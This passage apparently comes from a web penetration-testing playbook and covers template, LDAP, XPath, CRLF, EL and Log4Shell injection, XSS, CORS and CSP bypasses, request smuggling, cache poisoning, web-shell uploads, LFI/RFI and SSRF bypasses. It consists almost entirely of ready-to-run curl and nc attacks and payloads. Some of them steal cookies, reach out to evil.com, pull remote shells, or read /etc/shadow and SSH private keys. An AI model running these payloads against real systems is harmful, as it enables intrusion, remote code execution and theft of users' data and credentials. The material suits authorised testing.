# CouchDB
curl -x http://127.0.0.1:8080 -k '[URL]/_all_dbs'
curl -x http://127.0.0.1:8080 -k '[URL]/_users/_all_docs'
```

### 10.3 Server-Side Template Injection (SSTI)

```bash
# Universal detection
curl -x http://127.0.0.1:8080 -k '[URL]' -X POST \
  --data-raw 'name={{7*7}}'
# If response contains "49" → SSTI confirmed

# Payloads per engine:

# Jinja2 (Python - Flask/Django)
{{7*7}}
{{config}}
{{config.items()}}
{{request.environ}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[1].__subclasses__()[XXX]('id',shell=True,stdout=-1).communicate()}}

# Mako (Python)
${7*7}
<%import os%>${os.popen("id").read()}

# Twig (PHP - Symfony)
{{7*7}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}

# Freemarker (Java)
${7*7}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
[#assign ex="freemarker.template.utility.Execute"?new()]${ex("id")}

# Velocity (Java)
#set($x=7*7)$x
#set($runtime=$$class.forName("java.lang.Runtime"))
#set($cmd=$runtime.getMethod("exec","".class))

# ERB (Ruby - Rails)
<%= 7*7 %>
<%= system("id") %>
<%= `id` %>

# Handlebars (Node.js)
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').execSync('id');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}

# Pug/Jade (Node.js)
#{7*7}
-var x = root.process.mainModule.require('child_process').execSync('id').toString()
#{x}

# Smarty (PHP)
{php}echo system("id");{/php}
{system("id")}
```

**SSTI Decision Tree:**
```
Send: ${7*7} and {{7*7}}
→ If ${7*7}=49 → Mako, Freemarker, Velocity, EL, or Thymeleaf
→ If {{7*7}}=49 → Jinja2, Twig, Handlebars, or Nunjucks
→ If both → Test {{7*'7'}}
  → If 7777777 → Jinja2
  → If 49 → Twig
→ If neither → Test <%= 7*7 %> → ERB
→ If neither → Test #{7*7} → Pug/Jade
→ If neither → Test {7*7} → Smarty
→ If neither → Test #set($x=7*7)$x → Velocity
```

### 10.4 LDAP Injection

```bash
# Authentication bypass
curl -x http://127.0.0.1:8080 -k '[URL]/login' -X POST \
  --data-raw 'username=*&password=*'
curl -x http://127.0.0.1:8080 -k '[URL]/login' -X POST \
  --data-raw 'username=admin)(&password=anything'
curl -x http://127.0.0.1:8080 -k '[URL]/login' -X POST \
  --data-raw 'username=admin)(|(password=*&password=anything'
curl -x http://127.0.0.1:8080 -k '[URL]/login' -X POST \
  --data-raw 'username=*)(uid=*))(|(uid=*&password=anything'

# Enumeration via blind LDAP
curl -x http://127.0.0.1:8080 -k '[URL]/search?user=admin*'
curl -x http://127.0.0.1:8080 -k '[URL]/search?user=a*'
# Iterate to enumerate usernames

# LDAP attribute extraction
curl -x http://127.0.0.1:8080 -k '[URL]/search?user=*)(mail=*'
```

### 10.5 XPath/XQuery Injection

```bash
# Authentication bypass
curl -x http://127.0.0.1:8080 -k '[URL]/login' -X POST \
  --data-raw "username=' or '1'='1&password=' or '1'='1"
curl -x http://127.0.0.1:8080 -k '[URL]/login' -X POST \
  --data-raw "username=' or 1=1 or '&password=x"

# Data extraction
curl -x http://127.0.0.1:8080 -k '[URL]/search' -X POST \
  --data-raw "query='] | //user/password | //x['"
curl -x http://127.0.0.1:8080 -k '[URL]/search' -X POST \
  --data-raw "query=' or string-length(//user[1]/password)>0 or 'a'='"

# Blind XPath (boolean-based)
curl -x http://127.0.0.1:8080 -k "[URL]/search?id=1 and string-length(//user[1]/password)=5"
```

### 10.6 CRLF Injection

```bash
# HTTP Response Splitting
curl -x http://127.0.0.1:8080 -k '[URL]/redirect?url=http://target.com%0d%0aInjected-Header:true'
curl -x http://127.0.0.1:8080 -k '[URL]/redirect?url=http://target.com%0d%0a%0d%0a<script>alert(1)</script>'

# Header Injection via input reflected in headers
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/users' \
  -H 'X-Custom: value%0d%0aX-Injected: true'

# Set-Cookie Injection
curl -x http://127.0.0.1:8080 -k '[URL]/login?lang=en%0d%0aSet-Cookie:admin=true'

# Log Injection via CRLF
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/login' -X POST \
  --data-raw '{"username":"admin\r\n[INFO] Login successful for admin from 127.0.0.1","password":"test"}'

# Different CRLF encodings
%0d%0a    # URL encoded
%0D%0A    # URL encoded uppercase
\r\n      # Literal
%E5%98%8A%E5%98%8D  # Unicode
%0d       # CR only
%0a       # LF only
```

### 10.7 HTTP Parameter Pollution (HPP)

```bash
# Server-side HPP
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/transfer?to=victim&amount=100&to=attacker'
# Behavior varies by framework:
# ASP.NET: uses last value (to=attacker)
# PHP: uses last value
# Python/Django: uses last value
# Java/Tomcat: uses first value
# Ruby/Rails: uses last value
# Node.js/Express: returns array

# HPP for WAF bypass
curl -x http://127.0.0.1:8080 -k "[URL]/api/v1/search?q=SELECT&q= * FROM users"
# WAF sees "SELECT" and "* FROM users" separately, backend concatenates

# HPP in POST
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/transfer' -X POST \
  --data-raw 'to=victim&amount=100&to=attacker'

# Server-Side Parameter Pollution (SSPP)
# Inject parameters into internal requests
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user?name=test%26role=admin'
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user?name=test#role=admin'
```

### 10.8 Host Header Injection

```bash
# Password Reset Poisoning
curl -x http://127.0.0.1:8080 -k '[URL]/forgot-password' -X POST \
  -H 'Host: evil.com' \
  --data-raw '{"email":"victim@target.com"}'
# If reset email uses Host header → link points to evil.com

# Web Cache Poisoning via Host
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'Host: evil.com' -v

# Access control bypass
curl -x http://127.0.0.1:8080 -k '[URL]/admin' \
  -H 'Host: localhost'
curl -x http://127.0.0.1:8080 -k '[URL]/admin' \
  -H 'Host: 127.0.0.1'

# Double Host Header
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'Host: target.com' -H 'Host: evil.com'

# X-Forwarded-Host
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'X-Forwarded-Host: evil.com'
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'X-Host: evil.com'
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'X-Original-URL: /admin'
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'X-Rewrite-URL: /admin'

# Absolute URL with different Host
curl -x http://127.0.0.1:8080 -k 'http://[HOST]/' \
  -H 'Host: evil.com' \
  --request-target 'http://evil.com/'
```

### 10.9 Email Header Injection

```bash
# Injection via email/name field in forms
curl -x http://127.0.0.1:8080 -k '[URL]/contact' -X POST \
  --data-raw 'name=test%0aBcc:victim@test.com&email=test@test.com&message=test'

curl -x http://127.0.0.1:8080 -k '[URL]/contact' -X POST \
  --data-raw 'email=test@test.com%0aCc:victim@test.com&message=test'

# Subject injection
curl -x http://127.0.0.1:8080 -k '[URL]/contact' -X POST \
  --data-raw 'email=test@test.com%0aSubject:Phishing&message=test'
```

### 10.10 CSV/Formula Injection

```bash
# If system exports data to CSV/Excel
# Insert payload in fields that will be exported
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/users' -X POST \
  -H 'Content-Type: application/json' \
  --data-raw '{"name":"=cmd|'"'"' /C calc'"'"'!A1","email":"test@test.com"}'

# Formula Injection payloads:
# =cmd|'/C calc'!A1
# =HYPERLINK("http://evil.com/steal?data="&A1)
# +cmd|'/C calc'!A1
# -cmd|'/C calc'!A1
# @SUM(1+1)*cmd|'/C calc'!A1
# =IMPORTXML("http://evil.com","/")
# =IMAGE("http://evil.com/tracking.gif")

# Then export data to CSV and verify
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/export?format=csv'
```

### 10.11 Log Injection/Forging

```bash
# Inject into fields that go to logs
curl -x http://127.0.0.1:8080 -k '[URL]/login' -X POST \
  --data-raw 'username=admin%0a[SUCCESS] admin logged in from 10.0.0.1&password=test'

# Log4Shell in headers (if Java/Log4j)
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'User-Agent: ${jndi:ldap://evil.com/a}' \
  -H 'X-Forwarded-For: ${jndi:ldap://evil.com/a}' \
  -H 'Referer: ${jndi:ldap://evil.com/a}' \
  -H 'X-Api-Version: ${jndi:ldap://evil.com/a}' \
  -H 'Accept-Language: ${jndi:ldap://evil.com/a}'
```

### 10.12 SSI (Server-Side Includes) Injection

```bash
# If server supports SSI (.shtml, .stm)
curl -x http://127.0.0.1:8080 -k '[URL]/' -X POST \
  --data-raw 'name=<!--#exec cmd="id" -->'
curl -x http://127.0.0.1:8080 -k '[URL]/' -X POST \
  --data-raw 'name=<!--#include virtual="/etc/passwd" -->'
curl -x http://127.0.0.1:8080 -k '[URL]/' -X POST \
  --data-raw 'name=<!--#echo var="DOCUMENT_ROOT" -->'
```

### 10.13 XSLT Injection

```bash
# If system processes XML with XSLT
# Read file
<xsl:value-of select="document('/etc/passwd')"/>

# Code execution (depends on processor)
# Saxon: <xsl:value-of select="Runtime:exec(Runtime:getRuntime(),'id')" xmlns:Runtime="java:java.lang.Runtime"/>
# PHP: <xsl:value-of select="php:function('system','id')"/>
```

### 10.14 Expression Language (EL) Injection

```bash
# Java EL
curl -x http://127.0.0.1:8080 -k '[URL]/' -X POST \
  --data-raw 'name=${7*7}'
curl -x http://127.0.0.1:8080 -k '[URL]/' -X POST \
  --data-raw 'name=${applicationScope}'
curl -x http://127.0.0.1:8080 -k '[URL]/' -X POST \
  --data-raw 'name=${"".class.forName("java.lang.Runtime").getMethod("exec","".class).invoke("".class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}'

# Spring SpEL
curl -x http://127.0.0.1:8080 -k '[URL]/' -X POST \
  --data-raw 'name=#{7*7}'
curl -x http://127.0.0.1:8080 -k '[URL]/' -X POST \
  --data-raw 'name=#{T(java.lang.Runtime).getRuntime().exec("id")}'
```

---

## 🖥️ FASE 11: ADVANCED CLIENT-SIDE

### 11.1 Advanced XSS (Cross-Site Scripting)

**11.1.1 Reflected XSS - Payloads by Context:**

```bash
# HTML context
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<input onfocus=alert(1) autofocus>
<video><source onerror=alert(1)>

# HTML Attribute context
" onfocus="alert(1)" autofocus="
' onfocus='alert(1)' autofocus='
" onmouseover="alert(1)" x="

# JavaScript context
</script><script>alert(1)</script>
'-alert(1)-'
";alert(1)//
\";alert(1)//

# URL context
javascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

# Filter bypass
<scr<script>ipt>alert(1)</scr</script>ipt>
<SCRIPT>alert(1)</SCRIPT>
<ScRiPt>alert(1)</ScRiPt>
<script/x>alert(1)</script>
<script	>alert(1)</script>
<img src=x onerror="&#x61;lert(1)">
<img src=x onerror="eval(atob('YWxlcnQoMSk='))">
```

**11.1.2 Stored XSS:**

```bash
# Insert payload into persisted fields
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/profile' -X PUT \
  -H 'Content-Type: application/json' \
  --data-raw '{"name":"<img src=x onerror=alert(document.cookie)>","bio":"<svg onload=fetch(\"https://evil.com/\"+document.cookie)>"}'

# Common Stored XSS locations:
# - Usernames/profile names
# - Comments/reviews
# - File names (upload)
# - Metadata fields
# - Messages/chat
# - Email headers (if displayed)
```

**11.1.3 DOM XSS:**

```bash
# Common sources:
# document.location, document.URL, document.referrer
# location.hash, location.search
# window.name, postMessage data
# localStorage, sessionStorage

# Common sinks:
# innerHTML, outerHTML, document.write
# eval(), setTimeout(), setInterval()
# location.href, location.assign()
# jQuery.html(), jQuery.append()

# Test via URL fragments
curl -x http://127.0.0.1:8080 -k '[URL]/#<img src=x onerror=alert(1)>'
curl -x http://127.0.0.1:8080 -k '[URL]/?search=<img src=x onerror=alert(1)>'
```

**11.1.4 Blind XSS:**

```bash
# Payloads that call an external server when executed
# Insert into fields that an ADMIN may view (logs, tickets, feedback)
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/feedback' -X POST \
  --data-raw '{"message":"<script src=https://evil.com/xss.js></script>"}'
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/support' -X POST \
  --data-raw '{"subject":"Help","body":"<img src=x onerror=fetch(\"https://evil.com/blind?\"+document.cookie)>"}'

# In headers (User-Agent, Referer) that appear in admin panels
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'User-Agent: <script src=https://evil.com/xss.js></script>'
```

**11.1.5 Mutation XSS (mXSS):**

```bash
# Exploit differences between sanitizer and browser parser
<listing>&lt;img src=1 onerror=alert(1)&gt;</listing>
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">
<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>
```

### 11.2 CORS Detailed

```bash
# Basic CORS test
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user' \
  -H 'Origin: https://evil.com' -I

# Null Origin
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user' \
  -H 'Origin: null' -I

# Subdomain wildcard
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user' \
  -H 'Origin: https://evil.target.com' -I

# Prefix/Suffix matching
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user' \
  -H 'Origin: https://target.com.evil.com' -I
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user' \
  -H 'Origin: https://eviltarget.com' -I

# Different protocol
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user' \
  -H 'Origin: http://target.com' -I

# Check for Access-Control-Allow-Credentials: true
# If origin reflected + credentials=true → CRITICAL

# Preflight bypass
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/user' -X POST \
  -H 'Origin: https://evil.com' \
  -H 'Content-Type: text/plain' \
  --data-raw '{"action":"getData"}'
```

**CORS Impact:**
```
IF Access-Control-Allow-Origin: [reflects attacker] + Allow-Credentials: true:
→ CRITICAL: Authenticated cross-origin data theft
→ Attacker can read the victim's authenticated responses
```

### 11.3 CSP (Content Security Policy) Bypass

```bash
# Check CSP
curl -x http://127.0.0.1:8080 -k -I '[URL]' | grep -i "content-security-policy"

# Common bypasses:
# 1. unsafe-inline present → Direct XSS works
# 2. unsafe-eval present → eval()/Function() available
# 3. Wildcard * in domains → Include script from any CDN
# 4. data: in script-src → <script src="data:text/javascript,alert(1)">
# 5. Domain with JSONP → <script src="allowed-domain.com/jsonp?callback=alert(1)">
# 6. Domain with Angular/Vue → CSTI via template injection
# 7. base-uri not defined → <base href="https://evil.com/">
# 8. object-src not defined → <object data="data:text/html,...">
# 9. CSP via meta tag → Inject second meta tag to override
# 10. Report-only mode → CSP does not block, only reports

# Exfiltration via CSP bypass
# If img-src allows evil.com:
<img src="https://evil.com/steal?data="+document.cookie>
# If connect-src allows:
fetch("https://evil.com/steal?"+document.cookie)
# Via DNS prefetch:
<link rel="dns-prefetch" href="//data.evil.com">
```

### 11.4 Clickjacking

```bash
# Check protection
curl -x http://127.0.0.1:8080 -k -I '[URL]' | grep -iE "(x-frame-options|frame-ancestors)"

# If no X-Frame-Options or CSP frame-ancestors:
# → Page can be loaded in iframe
# → Clickjacking possible

# Bypasses:
# X-Frame-Options: SAMEORIGIN → Use target's subdomain
# X-Frame-Options only on some pages → Find page without protection
# Double framing (frame within frame)
# Sandbox attribute bypass
```

### 11.5 Open Redirect

```bash
# Common redirect parameters
curl -x http://127.0.0.1:8080 -k '[URL]/redirect?url=https://evil.com' -v
curl -x http://127.0.0.1:8080 -k '[URL]/login?next=https://evil.com' -v
curl -x http://127.0.0.1:8080 -k '[URL]/login?return_to=https://evil.com' -v
curl -x http://127.0.0.1:8080 -k '[URL]/login?redirect_uri=https://evil.com' -v
curl -x http://127.0.0.1:8080 -k '[URL]/logout?redirect=https://evil.com' -v

# Validation bypasses
//evil.com
/\evil.com
//evil.com/%2f..
https://target.com@evil.com
https://evil.com#target.com
https://evil.com?.target.com
https://target.com.evil.com
//evil%00.com
//%0d%0aevil.com
https://evil.com/%23@target.com
///evil.com
////evil.com
https:evil.com
javascript:alert(1)
data:text/html,<script>alert(1)</script>
//evil.com\@target.com
```

### 11.6 DOM Clobbering

```bash
# If system uses DOM references without validation
# Example: JS code uses document.getElementById("config").value
# Inject: <input id="config" value="malicious">

# Global property clobbering
<form id="x"><input id="y" value="evil"></form>
# Now x.y.value === "evil"

# Clobbering with anchors
<a id="CONFIG" href="javascript:alert(1)">
# document.getElementById("CONFIG").href === "javascript:alert(1)"

# Named property access
<img name="cookie" src="x">
# document.cookie now returns the img element

# Prototype pollution via DOM
<form id="__proto__"><input name="isAdmin" value="true"></form>
```

### 11.7 postMessage Attacks

```bash
# Check for postMessage listeners in JavaScript
# Look for: window.addEventListener("message", ...)
# Check if origin is validated

# Attacks:
# 1. No origin validation → Send malicious message from any domain
# 2. Weak validation (indexOf, startsWith) → Bypass with subdomain
# 3. Data used in innerHTML → XSS via postMessage
# 4. Data used in eval() → RCE via postMessage
# 5. Data used in location → Open redirect via postMessage
```

### 11.8 CSS Injection/Exfiltration

```bash
# If CSS injectable (without restrictive CSP style-src)
# Attribute exfiltration via CSS
input[value^="a"] { background: url(https://evil.com/?char=a) }
input[value^="b"] { background: url(https://evil.com/?char=b) }
# Repeat for each character → Extracts input values

# CSRF token exfiltration
input[name="csrf"][value^="a"] { background: url(https://evil.com/?csrf=a) }

# CSS Keylogger (via @font-face unicode-range)
# Detect characters typed in inputs

# Data exfiltration via @import
@import url(https://evil.com/steal.css);
```

### 11.9 Dangling Markup Injection

```bash
# When you can inject HTML but not JavaScript (CSP blocks scripts)
# Exfiltrate page data via unclosed tags

# Via img with unclosed tag
<img src="https://evil.com/steal?data=
# Everything after this until the next " is sent as a parameter

# Via base tag
<base href="https://evil.com/">
# All relative links now point to evil.com

# Via form action
<form action="https://evil.com/steal">
# Next submit goes to evil.com
```

### 11.10 Client-Side Prototype Pollution

```bash
# Via URL parameters (if parsed by vulnerable libraries)
[URL]/?__proto__[isAdmin]=true
[URL]/?constructor[prototype][isAdmin]=true
[URL]/#__proto__[isAdmin]=true

# Via JSON input
{"__proto__":{"isAdmin":true}}
{"constructor":{"prototype":{"isAdmin":true}}}

# Common gadgets (escalate PP to XSS):
# jQuery: __proto__.html → Inject HTML
# Lodash: __proto__.template → Client-side SSTI
# Vue.js: __proto__.v-bind:class → Attribute injection
```

---

## 🌊 FASE 12: HTTP PROTOCOL ATTACKS

### 12.1 Advanced HTTP Request Smuggling

**12.1.1 CL.TE (already covered in FASE 5, expanded here):**

```bash
# Frontend uses Content-Length, Backend uses Transfer-Encoding
printf 'POST / HTTP/1.1\r\nHost: [HOST]\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED' | \
  nc -w5 [HOST] 443
```

**12.1.2 TE.CL:**

```bash
# Frontend uses Transfer-Encoding, Backend uses Content-Length
printf 'POST / HTTP/1.1\r\nHost: [HOST]\r\nContent-Length: 3\r\nTransfer-Encoding: chunked\r\n\r\n8\r\nSMUGGLED\r\n0\r\n\r\n' | \
  nc -w5 [HOST] 443
```

**12.1.3 H2.CL (HTTP/2 → HTTP/1.1):**

```bash
# HTTP/2 request with fraudulent Content-Length
# Frontend processes HTTP/2 (ignores CL), backend downgrades to HTTP/1.1 (uses CL)
curl -x http://127.0.0.1:8080 -k --http2 '[URL]/' -X POST \
  -H 'Content-Length: 0' \
  --data-raw 'GET /admin HTTP/1.1\r\nHost: [HOST]\r\n\r\n'
```

**12.1.4 H2.TE:**

```bash
# HTTP/2 with Transfer-Encoding (should not exist in H2)
curl -x http://127.0.0.1:8080 -k --http2 '[URL]/' -X POST \
  -H 'Transfer-Encoding: chunked' \
  --data-raw '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: [HOST]\r\n\r\n'
```

**12.1.5 CL.0 (Content-Length: 0 ignored):**

```bash
# Backend ignores CL:0 and reads body anyway
printf 'POST / HTTP/1.1\r\nHost: [HOST]\r\nContent-Length: 0\r\n\r\nGET /admin HTTP/1.1\r\nHost: [HOST]\r\n\r\n' | \
  nc -w5 [HOST] 443
```

**12.1.6 Smuggling Detection:**

```bash
# Timing-based detection
# If request takes longer than normal → possible smuggling
# Send CL.TE and measure response time
# Send TE.CL and measure response time
# If one takes ~10s (timeout) → confirms backend interprets differently
```

### 12.2 Web Cache Poisoning

```bash
# Find unkeyed inputs (inputs not used in the cache key)
# Headers that may be reflected but are not part of the key

# X-Forwarded-Host
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'X-Forwarded-Host: evil.com' -v
# If reflected in response and response is cached → cache poisoning

# X-Forwarded-Scheme
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'X-Forwarded-Scheme: http' -v
# Can cause redirect to HTTP (without TLS)

# X-Original-URL / X-Rewrite-URL
curl -x http://127.0.0.1:8080 -k '[URL]/' \
  -H 'X-Original-URL: /admin' -v

# UTM parameters (usually not part of cache key)
curl -x http://127.0.0.1:8080 -k '[URL]/?utm_content=<script>alert(1)</script>' -v

# Fat GET (body in GET request)
curl -x http://127.0.0.1:8080 -k '[URL]/' -X GET \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-raw 'param=<script>alert(1)</script>'

# Check cache headers
# X-Cache: HIT/MISS, Age:, Cache-Control:, Vary:
```

### 12.3 Web Cache Deception

```bash
# Trick cache into caching authenticated page
# Add static extension to dynamic URL
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/me/profile.css' -H 'Authorization: Bearer [TOKEN]'
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/me/profile.js' -H 'Authorization: Bearer [TOKEN]'
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/me/profile.jpg' -H 'Authorization: Bearer [TOKEN]'
curl -x http://127.0.0.1:8080 -k '[URL]/account/settings.css'
curl -x http://127.0.0.1:8080 -k '[URL]/account/settings/nonexistent.js'

# Path confusion
curl -x http://127.0.0.1:8080 -k '[URL]/my-account/abc.css'
curl -x http://127.0.0.1:8080 -k '[URL]/my-account%2Fabc.css'
curl -x http://127.0.0.1:8080 -k '[URL]/my-account;abc.css'

# Then access without auth - if data is cached, cache deception confirmed
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/me/profile.css'

# Delimiter confusion
curl -x http://127.0.0.1:8080 -k '[URL]/my-account%23abc.css'
curl -x http://127.0.0.1:8080 -k '[URL]/my-account%3Fabc.css'
```

### 12.4 HTTP/2-Specific Attacks

```bash
# HTTP/2 CRLF Injection (headers in HTTP/2 should not have CRLF)
curl -x http://127.0.0.1:8080 -k --http2 '[URL]/' \
  -H $'X-Custom: value\r\nInjected: true'

# HTTP/2 Pseudo-header manipulation
# :method, :path, :authority, :scheme
curl -x http://127.0.0.1:8080 -k --http2 '[URL]/' \
  -H ':authority: evil.com'

# HTTP/2 Request Tunneling
# Use CONNECT to tunnel internal requests
```

---

## 📁 FASE 13: FILE UPLOAD & FILE INCLUSION

### 13.1 File Upload Attacks - COMPLETE

```bash
# Basic upload test
curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/upload' -X POST \
  -F 'file=@test.php;type=image/jpeg'

# Extension bypass
# Double extension
-F 'file=@shell.php.jpg'
-F 'file=@shell.jpg.php'
# Null byte (legacy)
-F 'file=@shell.php%00.jpg'
# Case variation
-F 'file=@shell.pHp'
-F 'file=@shell.PHP'
# Alternative extensions
-F 'file=@shell.php5'
-F 'file=@shell.phtml'
-F 'file=@shell.pht'
-F 'file=@shell.phps'
-F 'file=@shell.shtml'
-F 'file=@shell.jsp'
-F 'file=@shell.jspx'
-F 'file=@shell.asp'
-F 'file=@shell.aspx'
-F 'file=@shell.cer'
-F 'file=@shell.asa'
# Trailing characters
-F 'file=@shell.php.'
-F 'file=@shell.php '
-F 'file=@shell.php::$DATA'   # NTFS ADS
-F 'file=@shell.php%20'
-F 'file=@shell.php%0a'

# Content-Type bypass
-F 'file=@shell.php;type=image/jpeg'
-F 'file=@shell.php;type=image/png'
-F 'file=@shell.php;type=image/gif'
-F 'file=@shell.php;type=application/octet-stream'

# Magic Bytes bypass
# Prefix PHP file with GIF header
# GIF89a<?php system($_GET['cmd']); ?>
# Prefix with PNG/JPEG header

# SVG upload with XSS/XXE
# <svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>
# <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="data:image/svg+xml,&lt;svg xmlns='http://www.w3.org/2000/svg'&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/svg&gt;"/></svg>

# Polyglot files (valid as both image AND PHP/JS)
# GIFAR (GIF + JAR)
# PDF polyglot (PDF + HTML)

# Directory traversal in filename
-F 'file=@../../../etc/passwd;filename=../../../etc/cron.d/shell'
-F 'file=@shell.php;filename=../../shell.php'

# Zip Slip
# ZIP with entry like: ../../../etc/cron.d/shell

# Race condition in upload
# Upload + access before validation/move
for i in {1..100}; do
  curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/upload' -X POST -F 'file=@shell.php' &
  curl -x http://127.0.0.1:8080 -k '[URL]/uploads/shell.php' &
done

# ImageTragick (if ImageMagick is processing)
# push graphic-context
# viewbox 0 0 640 480
# fill 'url(https://evil.com/image.jpg"|id")'
# pop graphic-context

# Exiftool RCE (CVE-2021-22204)
# If server processes image metadata
```

### 13.2 LFI (Local File Inclusion)

```bash
# Basic
curl -x http://127.0.0.1:8080 -k '[URL]/?page=../../../etc/passwd'
curl -x http://127.0.0.1:8080 -k '[URL]/?file=../../../etc/passwd'
curl -x http://127.0.0.1:8080 -k '[URL]/?template=../../../etc/passwd'
curl -x http://127.0.0.1:8080 -k '[URL]/?path=../../../etc/passwd'
curl -x http://127.0.0.1:8080 -k '[URL]/?include=../../../etc/passwd'

# Filter bypasses
....//....//....//etc/passwd
..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%252e%252e%252f%252e%252e%252fetc%252fpasswd   # Double encoding
..%c0%af..%c0%afetc%c0%afpasswd                # UTF-8 overlong
..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd        # Unicode fullwidth
..%5c..%5c..%5cetc%5cpasswd                     # Backslash
/etc/passwd%00.png                              # Null byte (legacy)

# PHP Wrappers (if PHP)
curl -x http://127.0.0.1:8080 -k '[URL]/?page=php://filter/convert.base64-encode/resource=index.php'
curl -x http://127.0.0.1:8080 -k '[URL]/?page=php://input' -X POST --data-raw '<?php system("id"); ?>'
curl -x http://127.0.0.1:8080 -k '[URL]/?page=data://text/plain,<?php system("id"); ?>'
curl -x http://127.0.0.1:8080 -k '[URL]/?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCJpZCIpOyA/Pg=='
curl -x http://127.0.0.1:8080 -k '[URL]/?page=expect://id'
curl -x http://127.0.0.1:8080 -k '[URL]/?page=phar://uploads/evil.phar/test'
curl -x http://127.0.0.1:8080 -k '[URL]/?page=zip://uploads/evil.zip%23shell.php'

# LFI to RCE via Log Poisoning
# 1. Inject PHP into access log via User-Agent
curl -x http://127.0.0.1:8080 -k '[URL]/' -H 'User-Agent: <?php system($_GET["cmd"]); ?>'
# 2. Include log
curl -x http://127.0.0.1:8080 -k '[URL]/?page=/var/log/apache2/access.log&cmd=id'
# Common logs: /var/log/apache2/access.log, /var/log/nginx/access.log, /proc/self/environ

# LFI to RCE via Session
# 1. Inject PHP into session
curl -x http://127.0.0.1:8080 -k '[URL]/login' -X POST --data-raw 'username=<?php system("id"); ?>'
# 2. Include session file
curl -x http://127.0.0.1:8080 -k '[URL]/?page=/tmp/sess_[SESSION_ID]'

# Interesting files for LFI:
# /etc/passwd, /etc/shadow, /etc/hosts
# /proc/self/environ, /proc/self/cmdline, /proc/self/fd/[0-20]
# /proc/version, /proc/net/tcp
# ~/.bash_history, ~/.ssh/id_rsa, ~/.ssh/authorized_keys
# /var/log/auth.log, /var/log/apache2/access.log
# /var/lib/php/sessions/sess_[ID]
# /tmp/sess_[ID]
```

### 13.3 RFI (Remote File Inclusion)

```bash
# Remote inclusion (if allow_url_include=On in PHP)
curl -x http://127.0.0.1:8080 -k '[URL]/?page=http://evil.com/shell.txt'
curl -x http://127.0.0.1:8080 -k '[URL]/?page=http://evil.com/shell.txt%00'
curl -x http://127.0.0.1:8080 -k '[URL]/?page=ftp://evil.com/shell.txt'
curl -x http://127.0.0.1:8080 -k '[URL]/?page=\\evil.com\share\shell.php'
```

---

## 🔗 FASE 14: ADVANCED SSRF & DNS REBINDING

### 14.1 SSRF - Advanced Techniques

```bash
# Basic (already covered in FASE 6, expanded here)

# IP filter bypass
# Decimal
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://2130706433' # 127.0.0.1
# Octal
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://0177.0.0.1'
# Hex
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://0x7f000001'
# IPv6
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://[::1]'
